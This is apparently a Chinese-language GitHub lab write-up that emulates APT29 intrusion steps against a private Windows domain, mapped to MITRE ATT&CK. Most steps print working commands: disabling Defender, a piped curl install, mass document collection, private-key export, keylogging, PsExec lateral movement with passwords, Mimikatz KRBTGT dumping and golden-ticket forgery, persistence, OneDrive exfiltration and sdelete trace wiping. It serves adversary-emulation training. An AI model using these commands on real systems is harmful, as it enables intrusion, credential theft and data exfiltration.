# MITRE ATT\&CK 模擬攻擊流程(2023寫的)

以下為基於 MITRE ATT\&CK 框架的紅隊攻擊模擬流程，涵蓋系統準備、初始入侵、資料收集、持久性建立、橫向移動等階段。每步驟均對應 ATT\&CK 戰術與技術（T 編號），並提供具體指令與工具設置。所有圖片連結和 GitHub 連結均保留。

---
<!-- Banner -->
<p align="center">
  <img src="assets/banner.png" alt="APT29 Banner" width="100%">
</p>

<!-- Badges -->
<p align="center">
  <img src="https://img.shields.io/github/license/and910805/APT29?color=blue" alt="License">
  <img src="https://img.shields.io/github/last-commit/and910805/APT29?color=green" alt="Last Commit">
  <img src="https://img.shields.io/github/stars/and910805/APT29?style=social" alt="Stars">
  <img src="https://img.shields.io/badge/MITRE-ATT%26CK-red" alt="MITRE ATT&CK">
</p>


## 🎭 APT29 簡介

APT29（又稱 **Cozy Bear**、**The Dukes**），被廣泛認為與俄羅斯情報單位 **SVR（對外情報局）** 有關。這個組織以其隱匿性與長期滲透能力聞名，經常針對政府、外交、軍事、能源與研究機構進行攻擊。
APT29 的代表性行動包括：

* **2014–2016 美國民主黨全國委員會（DNC）駭入事件**：與 APT28 一同入侵，竊取政治文件與郵件。
* **SolarWinds 供應鏈攻擊（2020）**：透過竄改 Orion 軟體更新，影響數千家組織與美國政府機構。
* **COVID-19 疫苗研究攻擊（2020）**：針對多國研究機構竊取疫苗研發數據。

APT29 在 MITRE ATT\&CK 框架中的常見 TTPs 包含：

* **初始入侵**：魚叉式釣魚（T1566.001）、供應鏈攻擊（T1195）。
* **執行**：PowerShell（T1059.001）、惡意 DLL 側載（T1574.002）。
* **持久化**：Windows 服務註冊表修改（T1543.003）、Scheduled Task（T1053.005）。
* **橫向移動**：Pass-the-Hash（T1550.002）、Remote Desktop Protocol（T1021.001）。
* **資料竊取與外洩**：壓縮加密封裝（T1560）、HTTP/HTTPS 通道傳輸（T1071.001）。


## 環境準備

### 受害者系統設置
- **目標系統**：
  - Windows Server 2019 Datacenter
  - Windows 10 Pro 1903（克隆虛擬機，運行 `Sysprep` 重置系統資訊）
- **網路配置**：
  - Kali 主機：`192.168.0.102`
  - 受害者 1：`10.0.2.15`
  - 受害者 2：`192.168.0.101`
- **系統配置**：
  1. 修改計算機名，加入 `apt.local` 域。
  2. 創建域帳戶 `jack` 和 `john`，加入 Domain Admin 組，密碼：`Passw0rd!`。
  3. 關閉 Windows Defender（使用 DefenderControl）。
  4. 禁用自動更新（可通過組策略實現）。
  5. 啟用 RDP，授予用戶遠端登錄權限。
  6. 安裝 Office 2019 和 Chrome 瀏覽器。
  7. 啟用 WinRM 服務：
     ```bash
     Enable-PSRemoting -Force
     Set-Service WinRM -StartMode Automatic
     Get-WmiObject -Class win32_service | Where-Object {$_.Name -like "WinRM"}
     Set-Item wsman:\localhost\Client\TrustedHosts -value "10.0.0.*"
     Get-Item WSMan:\localhost\Client\TrustedHosts
     ```

### 紅隊工具設置
1. **啟動 Elasticsearch 和 Kibana**：
   ```bash
   sudo docker start elasticsearch
   sudo systemctl start kibana
   ```
2. **下載 Payload**：
   - 從 [GitHub](https://github.com/center-for-threat-informed-defense/adversary_emulation_library/tree/master/apt29/Archive/CALDERA_DIY/evals/payloads) 下載所需 payloads。

3. **安裝 Pupy**：
   ```bash
   sudo docker image pull cyb3rward0g/docker-pupy:f8c829dd66449888ec3f4c7d086e607060bca892
   sudo docker tag cyb3rward0g/docker-pupy:f8c829dd66449888ec3f4c7d086e607060bca892 docker-pupy
   sudo docker run --rm -it -p 1234:1234 -v "/opt/payloads:/tmp/payloads" docker-pupy python pupysh.py
   ```

4. **安裝 PoshC2**：
   ```bash
   curl -sSL https://raw.githubusercontent.com/nettitude/PoshC2/master/Install.sh | sudo bash
   sudo posh-project -n posh1
   sudo posh-config
   ```

5. **克隆 MITRE ATT&CK Arsenal**：
   ```bash
   git clone https://github.com/mitre-attack/attack-arsenal.git
   ```

6. **設置 WebDAV 共享**（用於傳輸 payload）：
   ```bash
   sudo apt install apache2
   sudo mkdir /var/www/webdav
   sudo chown -R www-data:www-data /var/www/
   sudo a2enmod dav
   sudo a2enmod dav_fs
   sudo vim /etc/apache2/sites-available/000-default.conf
   sudo systemctl restart apache2.service
   sudo cp ~/day1/payloads/python.exe /var/www/webdav/
   cd /var/www/webdav
   sudo chown -R www-data:www-data python.exe
   ```

7. **設置 Redirector（端口轉發）**：
   ```bash
   sudo apt install socat
   sudo socat TCP-LISTEN:443,fork TCP:192.168.0.102:443 &
   sudo socat TCP-LISTEN:1234,fork TCP:192.168.0.102:1234 &
   sudo socat TCP-LISTEN:8443,fork TCP:192.168.0.102:8443 &
   ```

---

## 攻擊流程

### Step 1: 初始入侵 (Initial Access)
- **戰術**：用戶執行 (T1204), 偽裝 (T1036), 非標準端口 (T1065), 命令列 (T1059), PowerShell (T1086)
- **描述**：誘導用戶執行偽裝成 Word 文檔的螢幕保護程式（`python.exe`），通過 RC4 加密在端口 1234 建立 C2 連線，開啟 `cmd.exe` 和 `powershell.exe` shell。
- **操作**：
  1. 啟動監聽：
     ![監聽](https://hackmd.io/_uploads/B1kpiMfIA.png)
  2. 用戶點擊 `python.exe`：
     ![點擊 exe](https://hackmd.io/_Uploads/BkUG2GzLA.png)
  3. 開啟 shell：
     ![開啟 shell](https://hackmd.io/_Uploads/rJlKhGzIA.png)

### Step 2: 快速收集與滲出 (Collection & Exfiltration)
- **戰術**：文件發現 (T1083, T1119), 資料收集 (T1005), 資料壓縮 (T1002), 滲出 (T1041)
- **描述**：搜尋文件（`.doc`, `.pdf`, `.jpg` 等），壓縮為 `Draft.Zip`，通過 C2 連線滲出。
- **操作**：
  ```powershell
  $files = Get-ChildItem -Path $env:USERPROFILE\ -Include *.doc,*.pdf,*.jpg -Recurse | Select-Object -ExpandProperty FullName
  Compress-Archive -LiteralPath $files -CompressionLevel Optimal -DestinationPath $env:APPDATA\Draft.Zip -Force
  ```
  ![壓縮文件](https://hackmd.io/_Uploads/rksJaMG80.png)
  ![收集與壓縮](https://hackmd.io/_Uploads/S1-gCzfLR.png)
  ![滲出](https://hackmd.io/_Uploads/HJVmJmMIA.png)

### Step 3: 部署隱形工具包 (Execution & Privilege Escalation)
- **戰術**：上傳 payload (T1105), 混淆腳本 (T1027), UAC 繞過 (T1122, T1088)
- **描述**：上傳隱藏於圖片中的 PowerShell 腳本，通過 UAC 繞過提升權限。
- **操作**：
  ![上傳 payload](https://hackmd.io/_Uploads/r1FOomfUR.png)
  ![UAC 繞過](https://hackmd.io/_Uploads/BJ9MjXzLR.png)
  ![高權限會話](https://hackmd.io/_Uploads/r1-knmz8C.png)

### Step 4: 防禦規避與發現 (Defense Evasion & Discovery)
- **戰術**：PowerShell 執行 (T1086), 解壓工具 (T1140), 進程發現 (T1057), 文件刪除 (T1107)
- **描述**：下載並解壓 Sysinternals Suite，枚舉進程，終止初始訪問進程並刪除痕跡。
- **操作**：
  ```python
  import os, zipfile, requests
  download_url = 'https://download.sysinternals.com/files/SysinternalsSuite.zip'
  download_path = '/tmp/SysinternalsSuite.zip'
  extract_path = '/tmp/SysinternalsSuite'
  download_file(download_url, download_path)
  unzip_file(download_path, extract_path)
  create_zip(extract_path, 'SysinternalsSuite.zip')
  ```
  ![上傳 Sysinternals](https://hackmd.io/_Uploads/Hye2JsMUA.png)
  ![解壓縮](https://hackmd.io/_Uploads/ryWlbifIC.png)
  ![解壓完成](https://hackmd.io/_Uploads/SJC-boGLA.png)
  ![進程枚舉](https://hackmd.io/_Uploads/H1VRboMUA.png)
  ![關閉後門](https://hackmd.io/_Uploads/SkjDfiGL0.png)
  ![清理後門](https://hackmd.io/_Uploads/BkIjGoM8C.png)
  ```powershell
  .\sdelete64.exe /accepteula "$env:USERPROFILE\Desktop\?$cod.3aka3.scr"
  .\sdelete64.exe /accepteula "$env:APPDATA\Draft.Zip"
  .\sdelete64.exe /accepteula "$env:USERPROFILE\Downloads\SysinternalsSuite.zip"
  ```

### Step 5: 持久性 (Persistence)
- **戰術**：新服務 (T1050), 啟動資料夾 (T1060)
- **描述**：創建新服務及啟動資料夾中的惡意 payload，確保系統重啟後執行。
- **操作**：
  ```powershell
  New-Service -Name "MyService" -Binary "C:\Path\To\Your\Binary.exe" -StartupType Automatic
  $startupPath = "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\malicious.lnk"
  $WScriptShell = New-Object -ComObject WScript.Shell
  $shortcut = $WScriptShell.CreateShortcut($startupPath)
  $shortcut.TargetPath = "C:\Path\To\Your\Malicious.exe"
  $shortcut.Save()
  ```

### Step 6: 憑證訪問 (Credential Access)
- **戰術**：權限檢查 (T1036), 私鑰收集 (T1145), 瀏覽器憑證 (T1081, T1003)
- **描述**：使用 `accesschk.exe` 查看權限，收集私鑰及瀏覽器憑證。
- **操作**：
  ```powershell
  & "C:\Program Files\SysinternalsSuite\accesschk.exe"
  Get-ChildItem -Path Cert:\CurrentUser\My | ForEach-Object {
      if ($_.PrivateKey) {
          $privateKeyFile = "$env:USERPROFILE\Desktop\$($_.Subject -replace '[^a-zA-Z0-9]','_').key"
          $privateKeyContent = [System.Convert]::ToBase64String($_.PrivateKey.Export([System.Security.Cryptography.X509Certificates.X509ContentType]::Pkcs12, ""))
          [System.IO.File]::WriteAllText($privateKeyFile, $privateKeyContent)
      }
  }
  ```
  ![瀏覽器憑證](https://hackmd.io/_Uploads/rklw_sGIR.png)

### Step 7: 收集與滲出 (Collection & Exfiltration)
- **戰術**：螢幕截圖 (T1113), 剪貼板數據 (T1115), 鍵盤記錄 (T1056)
- **描述**：收集螢幕截圖、剪貼板數據及鍵盤記錄，壓縮並滲出。
- **操作**：
  ```powershell
  Add-Type -AssemblyName System.Windows.Forms, System.Drawing
  $bitmap = New-Object System.Drawing.Bitmap([System.Windows.Forms.Screen]::PrimaryScreen.Bounds.Width, [System.Windows.Forms.Screen]::PrimaryScreen.Bounds.Height)
  $graphics = [System.Drawing.Graphics]::FromImage($bitmap)
  $graphics.CopyFromScreen(0, 0, 0, 0, $bitmap.Size)
  $bitmap.Save("$env:USERPROFILE\Desktop\screenshot.png", [System.Drawing.Imaging.ImageFormat]::Png)
  $bitmap.Dispose()
  Get-Clipboard | Out-File "$env:USERPROFILE\Desktop\clipboard.txt"
  ```
  ```powershell
  Keystroke-Check
  Get-Keystrokes; Start-Sleep -Seconds 15; View-Job -JobName "Keystrokes"
  ```

### Step 8: 橫向移動 (Lateral Movement)
- **戰術**：域內主機枚舉 (T1018), 進程發現 (T1057), 遠端執行 (T1077, T1035)
- **描述**：使用 LDAP 枚舉域內主機，通過 PSExec 執行新 payload。
- **操作**：
  ```powershell
  Ad-Search Computer Name *
  Invoke-Command -ComputerName PC1 -ScriptBlock { Get-Process -IncludeUserName | Select-Object UserName,SessionId }
  .\PsExec64.exe -accepteula \\PC1 -u "apt.local\jack" -p "Passw0rd!" -i 5 "C:\Windows\Temp\python.exe"
  ```

### Step 9: 收集與清理 (Collection & Defense Evasion)
- **戰術**：文件收集 (T1005), 壓縮 (T1002), 滲出 (T1041), 清理 (T1107)
- **描述**：收集文件，壓縮並加密，通過 C2 滲出，使用 `sdelete` 清理痕跡。
- **操作**：
  ```powershell
  $files = Get-ChildItem -Path $env:USERPROFILE\ -Include *.doc,*.xps,*.xls,*.ppt,*.pps,*.wps,*.wpd,*.ods,*.odt,*.lwp,*.jtd,*.pdf,*.zip,*.rar,*.docx,*.url,*.xlsx,*.pptx,*.ppsx,*.pst,*.ost,*psw*,*pass*,*login*,*jack*,*sifr*,*sifer*,*vpn,*.jpg,*.txt,*.lnk -Recurse | Select-Object -ExpandProperty FullName
  Compress-Archive -LiteralPath $files -DestinationPath "$env:APPDATA\working.zip" -Force
  .\Rar.exe a -hpfGzq5yKw "$env:USERPROFILE\Desktop\working.zip" "$env:APPDATA\working.zip"
  ```
  ```powershell
  .\sdelete64.exe /accepteula "C:\Windows\Temp\Rar.exe"
  .\sdelete64.exe /accepteula "$env:APPDATA\working.zip"
  .\sdelete64.exe /accepteula "$env:USERPROFILE\Desktop\working.zip"
  ```

### Step 10: 持久性執行 (Persistence)
- **戰術**：服務執行 (T1035), 啟動資料夾 (T1060), 令牌濫用 (T1106, T1134)
- **描述**：重啟受害者系統，觸發持久性機制，執行惡意 payload。
- **操作**：
  ![重啟受害者](https://hackmd.io/_Uploads/SkbI13L80.png)
  ![觸發持久性](https://hackmd.io/_Uploads/ryotJnLUA.png)
  ```powershell
  sc delete "javamtsup"
  Remove-Item -Force -Path "HKLM:\SOFTWARE\Javasoft"
  Remove-Item "C:\Windows\System32\hostui.exe"
  Remove-Item "C:\Windows\System32\hostui.bat"
  Remove-Item "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\hostui.lnk"
  ```

### Step 11: 初始入侵（進階） (Initial Access)
- **戰術**：釣魚連結 (T1204), 備用數據流 (T1096), 註冊表持久性 (T1060)
- **描述**：用戶點擊偽裝連結，執行隱藏於備用數據流的 DLL，建立 C2 連線。
- **操作**：
  ![進階入侵](https://hackmd.io/_Uploads/HyPrhguUC.png)

### Step 12: 強化訪問 (Defense Evasion)
- **戰術**：時間戳修改 (T1099), 註冊表枚舉 (T1012, T1063)
- **描述**：修改 DLL 時間戳，枚舉防毒軟體及已安裝軟體。
- **操作**：
  ```powershell
  loadmoduleforce /home/kali/payloads/day2/stepTwelve.ps1
  detectav
  software
  ```
  ![時間戳修改](https://hackmd.io/_Uploads/SJczm-dL0.png)
  ![檢測防毒](https://hackmd.io/_Uploads/ByRUr-uU0.png)
  ![枚舉軟體](https://hackmd.io/_Uploads/HJFPBWO80.png)

### Step 13: 本地枚舉 (Discovery)
- **戰術**：系統資訊收集 (T1082, T1063, T1016, T1057)
- **描述**：收集計算機名、域名、當前用戶及進程資訊。
- **操作**：
  ```powershell
  loadmoduleforce /home/kali/payloads/day2/stepThirteen.ps1
  comp
  domain
  user
  pslist
  ```
  ![計算機名](https://hackmd.io/_Uploads/Hkma_b_IC.png)
  ![域名](https://hackmd.io/_Uploads/HJLA_-d8A.png)
  ![用戶](https://hackmd.io/_Uploads/BJ4gF-_UC.png)
  ![進程列表](https://hackmd.io/_Uploads/SJR-tbOU0.png)

### Step 14: 提權 (Privilege Escalation)
- **戰術**：UAC 繞過 (T1122, T1088), WMI 執行 (T1047), 憑證轉儲 (T1003)
- **描述**：通過 UAC 繞過提權，使用 WMI 執行 Mimikatz 轉儲憑證。
- **操作**：
  ```powershell
  loadmoduleforce /home/kali/payloads/day2/stepFourteen_bypassUAC.ps1
  bypass
  ```
  ![提權](https://hackmd.io/_Uploads/S1l_y2b_LC.png)

### Step 15: 持久性 (Persistence)
- **戰術**：WMI 事件訂閱 (T1084)
- **描述**：設置 WMI 事件觸發器，於用戶登錄時執行 payload。
- **操作**：
  ```powershell
  loadmoduleforce /home/kali/payloads/day2/stepFifteen_wmi.ps1
  wmi
  ```

### Step 16: 橫向移動 (Lateral Movement)
- **戰術**：域控制器枚舉 (T1018), 憑證使用 (T1078), 憑證轉儲 (T1003)
- **描述**：枚舉域控制器，複製 Mimikatz 並轉儲 KRBTGT 哈希，生成黃金票據。
- **操作**：
  ```powershell
  loadmoduleforce /home/kali/payloads/day2/powerview.ps1
  get-netdomaincontroller
  Invoke-Command -Session $oejtw -scriptblock {C:\Windows\System32\m.exe privilege::debug "lsadump::lsa /inject /name:krbtgt" exit}
  ```

### Step 17: 收集 (Collection)
- **戰術**：電子郵件收集 (T1114), 文件收集 (T1005), 壓縮 (T1002, T1027)
- **描述**：收集電子郵件及文件，壓縮並偽裝成 GIF 文件。
- **操作**：
  ```powershell
  loadmoduleforce /home/kali/payloads/day2/stepSeventeen_email.ps1
  psemail
  zip C:\Windows\Temp\WindowsParentalControlMigration.tmp C:\Windows\Temp\WindowsParentalControlMigration
  ```

### Step 18: 滲出 (Exfiltration)
- **戰術**：映射雲端服務 (T1102), 數據滲出 (T1048)
- **描述**：將 OneDrive 映射為網路驅動器，滲出壓縮文件。
- **操作**：
  ```powershell
  net use y: https://d.docs.live.net/E3_________C93 /user:apt.local@outlook.com "D{IFt&______-@XV"
  Copy-Item "C:\Windows\Temp\WindowsParentalControlMigration.tmp" -Destination "Y:\WindowsParentalControlMigration.tmp"
  ```

### Step 19: 清理 (Defense Evasion)
- **戰術**：反射性加載 (T1055), 文件刪除 (T1107)
- **描述**：使用 `sdelete` 刪除相關文件，清除痕跡。
- **操作**：
  ```powershell
  wipe "C:\Windows\System32\m.exe"
  wipe "C:\Windows\Temp\WindowsParentalControlMigration.tmp"
  wipe "C:\Windows\Temp\WindowsParentalControlMigration\MITRE-ATTACK-EVALS.HTML"
  ```
  ![清理](https://hackmd.io/_Uploads/Bk9C2ZtIC.png)

### Step 20: 利用持久性 (Persistence & Lateral Movement)
- **戰術**：註冊表執行 (T1085), WMI 訂閱 (T1084), 黃金票據 (T1097), 新帳戶創建 (T1136)
- **描述**：重啟受害者觸發持久性機制，使用黃金票據建立遠端會話，創建新帳戶。
- **操作**：
  ```powershell
  restart-computer -force
  Invoke-Mimikatz-Evals -command "kerberos::golden /domain:apt.local /sid:S-1-5-21-374680414-1105030488-2607252970 /rc4:5fae7c899798b24d56c697f86e8cc7d6 /user:john /ptt"
  Invoke-Command -ComputerName PC1 -ScriptBlock {net user /add toby "pamBeesly<3"}
  ```
  ![重啟觸發](https://hackmd.io/_Uploads/ByZcJftLA.png)

### 清理後門
- **描述**：移除持久性機制及相關文件。
- **操作**：
  ```powershell
  sc delete "javamtsup"
  Remove-Item -Force -Path "HKLM:\SOFTWARE\Javasoft"
  Remove-Item "C:\Windows\System32\hostui.exe"
  Remove-Item "C:\Windows\System32\hostui.bat"
  Remove-Item "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\hostui.lnk"
  ```

---

## 注意事項
- 所有指令需在合法授權環境下執行，確保符合法規要求。
- 建議定期檢查 payload 與工具的更新，確保相容性。
- 可根據實際環境調整 IP 地址、路徑及密碼。

---
